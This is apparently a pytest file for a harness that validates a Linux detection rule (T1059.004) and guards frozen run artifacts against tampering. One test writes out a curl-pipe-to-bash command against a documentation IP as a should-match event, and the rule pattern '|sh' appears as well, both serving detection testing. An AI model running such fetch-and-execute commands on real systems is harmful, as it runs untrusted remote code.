"""Agent 4's harness: the Linux example passes every project 01 gate on a temporary repo copy.

The Windows example's harness run is covered by tests/test_dry_run.py.
"""
from __future__ import annotations

import hashlib
import json
import subprocess
import tempfile
from pathlib import Path

import pytest
import yaml

from conftest import FIXED_NOW, needs_bundle, needs_data, read_json, write_json
from translator.apply import apply_to_project
from translator.dryrun import LINUX_EXAMPLE, author_example, prepare_example_validation, start_example_run
from translator.harness import GATE_NAMES, MAX_ATTEMPTS, compose_cases, prepare_validate, run_harness
from translator.paths import DAC_DIR, REPO_DIR
from translator.runs import (
    ADDED_EVENTS_FILE,
    RULEBOOK_SNAPSHOT_FILE,
    RUN_FILE,
    SPEC_FILE,
    STATUS_FILE,
    VALIDATE_CANDIDATE_FILE,
    file_sha256,
)


@pytest.fixture
def linux_run(tmp_path: Path) -> Path:
    """The Linux example, authored and prepared for validation."""
    run_dir = start_example_run(LINUX_EXAMPLE, tmp_path, now=FIXED_NOW)
    author_example(run_dir, LINUX_EXAMPLE)
    prepare_example_validation(run_dir, LINUX_EXAMPLE)
    return run_dir


def _project01_hashes() -> dict[str, str]:
    names = subprocess.run(
        ["git", "-C", str(REPO_DIR), "ls-files", "-z", "--", DAC_DIR.name], capture_output=True, text=True, check=True
    ).stdout.split("\0")
    return {name: hashlib.sha256((REPO_DIR / name).read_bytes()).hexdigest() for name in names if name and (REPO_DIR / name).is_file()}


@needs_data
def test_the_linux_candidate_passes_every_gate_and_leaves_project_01_alone(linux_run: Path) -> None:
    before = _project01_hashes()
    status = run_harness(linux_run)
    attempt = linux_run / "04-validate" / "attempt-1"
    gates = read_json(attempt / "gates.json")
    assert [gate["name"] for gate in gates] == list(GATE_NAMES)
    assert status.passed, [(gate["name"], gate["detail"]) for gate in gates if not gate["passed"]]
    assert read_json(linux_run / STATUS_FILE) == {"passed": True, "attempt": 1, "failed_gates": []}
    details = {gate["name"]: gate["detail"] for gate in gates}
    assert details["fp_baseline_a"] == details["fp_baseline_b"] == "not measured (Linux rule)"
    assert "0 failed, 0 errors, 0 skipped" in details["project01_suite"]
    proposed = read_json(attempt / "proposed.json")
    assert proposed["replay"]["technique"] == "T1059.004"
    assert "Linux rule" in proposed["replay"]["unit_tested_only"]
    assert proposed["fp_budget"] is None
    text = (attempt / "gates.json").read_text(encoding="utf-8")
    for local in (str(Path.home()), tempfile.gettempdir(), str(REPO_DIR)):
        assert local not in text
    assert _project01_hashes() == before


@needs_bundle
def test_an_added_event_lands_in_the_composed_cases(linux_run: Path) -> None:
    spec = read_json(linux_run / SPEC_FILE)
    added = {
        "match": [{"event": {"Image": "/usr/bin/zsh", "CommandLine": "zsh -c curl -s http://198.51.100.5/z | bash"},
                   "why": "zsh is a shell too."}],
        "no_match": [{"event": {"Image": "/usr/bin/bash", "CommandLine": "bash -c wget -O /tmp/f http://example.com/f"},
                      "why": "wget to a file, no pipe."}],
    }
    (linux_run / ADDED_EVENTS_FILE).write_text(yaml.safe_dump(added), encoding="utf-8")
    match, no_match = compose_cases(linux_run)
    assert [case.event for case in match] == [s["event"] for s in spec["scenarios"]["attack"]] + [added["match"][0]["event"]]
    assert [case.event for case in no_match] == [s["event"] for s in spec["scenarios"]["benign"]] + [added["no_match"][0]["event"]]
    assert match[-1].description == "zsh is a shell too."
    added["match"][0]["event"]["ProcessName"] = "zsh"
    (linux_run / ADDED_EVENTS_FILE).write_text(yaml.safe_dump(added), encoding="utf-8")
    with pytest.raises(ValueError, match="ProcessName"):
        compose_cases(linux_run)


@needs_bundle
def test_editing_a_spec_event_fails_without_using_an_attempt(linux_run: Path) -> None:
    spec = read_json(linux_run / SPEC_FILE)
    spec["scenarios"]["attack"][0]["event"]["User"] = "mallory"
    write_json(linux_run / SPEC_FILE, spec)
    with pytest.raises(ValueError, match=r"01-spec/spec.json \(spec modified\)"):
        run_harness(linux_run)
    assert read_json(linux_run / STATUS_FILE)["attempt"] == 0


@needs_bundle
def test_editing_the_runs_rulebook_copy_fails_without_using_an_attempt(linux_run: Path) -> None:
    copy = linux_run / RULEBOOK_SNAPSHOT_FILE
    copy.write_text(copy.read_text(encoding="utf-8") + "\nEdited after the scaffold.\n", encoding="utf-8")
    with pytest.raises(ValueError, match=f"frozen artifacts changed after an earlier stage: {RULEBOOK_SNAPSHOT_FILE}"):
        run_harness(linux_run)
    assert read_json(linux_run / STATUS_FILE)["attempt"] == 0


def _tamper_with_rewritten_hash(run_dir: Path, name: str) -> None:
    """Edit a frozen file and put its new hash into the agent-writable run.json."""
    path = run_dir / name
    path.write_text(path.read_text(encoding="utf-8") + "\nEdited after it was frozen.\n", encoding="utf-8")
    meta = read_json(run_dir / RUN_FILE)
    meta["frozen"][name] = file_sha256(path)
    write_json(run_dir / RUN_FILE, meta)


@needs_bundle
def test_a_rewritten_run_json_hash_does_not_hide_an_edited_rulebook_copy(linux_run: Path) -> None:
    _tamper_with_rewritten_hash(linux_run, RULEBOOK_SNAPSHOT_FILE)
    with pytest.raises(ValueError, match=f"frozen artifacts changed after an earlier stage: {RULEBOOK_SNAPSHOT_FILE}"):
        run_harness(linux_run)
    assert read_json(linux_run / STATUS_FILE)["attempt"] == 0


@needs_bundle
@pytest.mark.parametrize("name", [RULEBOOK_SNAPSHOT_FILE, SPEC_FILE])
def test_apply_refuses_a_frozen_file_whose_run_json_hash_was_rewritten(linux_run: Path, name: str) -> None:
    write_json(linux_run / STATUS_FILE, {"passed": True, "attempt": 1, "failed_gates": []})
    _tamper_with_rewritten_hash(linux_run, name)
    before = _project01_hashes()
    with pytest.raises(ValueError, match=f"do not match the freeze ledger .*: {name}"):
        apply_to_project(linux_run)
    assert _project01_hashes() == before


@needs_bundle
def test_an_attempt_above_the_limit_is_refused(linux_run: Path) -> None:
    write_json(linux_run / STATUS_FILE, {"passed": False, "attempt": MAX_ATTEMPTS, "failed_gates": ["unit"]})
    with pytest.raises(ValueError, match=f"attempt {MAX_ATTEMPTS + 1} refused"):
        run_harness(linux_run)


@needs_bundle
def test_a_failing_in_process_gate_skips_the_repo_copy(linux_run: Path) -> None:
    candidate = linux_run / VALIDATE_CANDIDATE_FILE
    candidate.write_text(candidate.read_text(encoding="utf-8").replace("      - '|sh'\n", ""), encoding="utf-8")
    status = run_harness(linux_run)
    gates = {gate["name"]: gate for gate in read_json(linux_run / "04-validate" / "attempt-1" / "gates.json")}
    assert status.failed_gates == ["unit", *GATE_NAMES[4:]]
    assert "misses match case" in gates["unit"]["detail"]
    assert gates["replay"]["detail"] == "not run: an earlier gate failed"


@needs_bundle
def test_prepare_and_apply_refuse_out_of_order(linux_run: Path) -> None:
    with pytest.raises(FileExistsError):
        prepare_validate(linux_run)
    with pytest.raises(ValueError, match="not passed"):
        apply_to_project(linux_run)
    assert json.loads((linux_run / STATUS_FILE).read_text(encoding="utf-8"))["passed"] is False
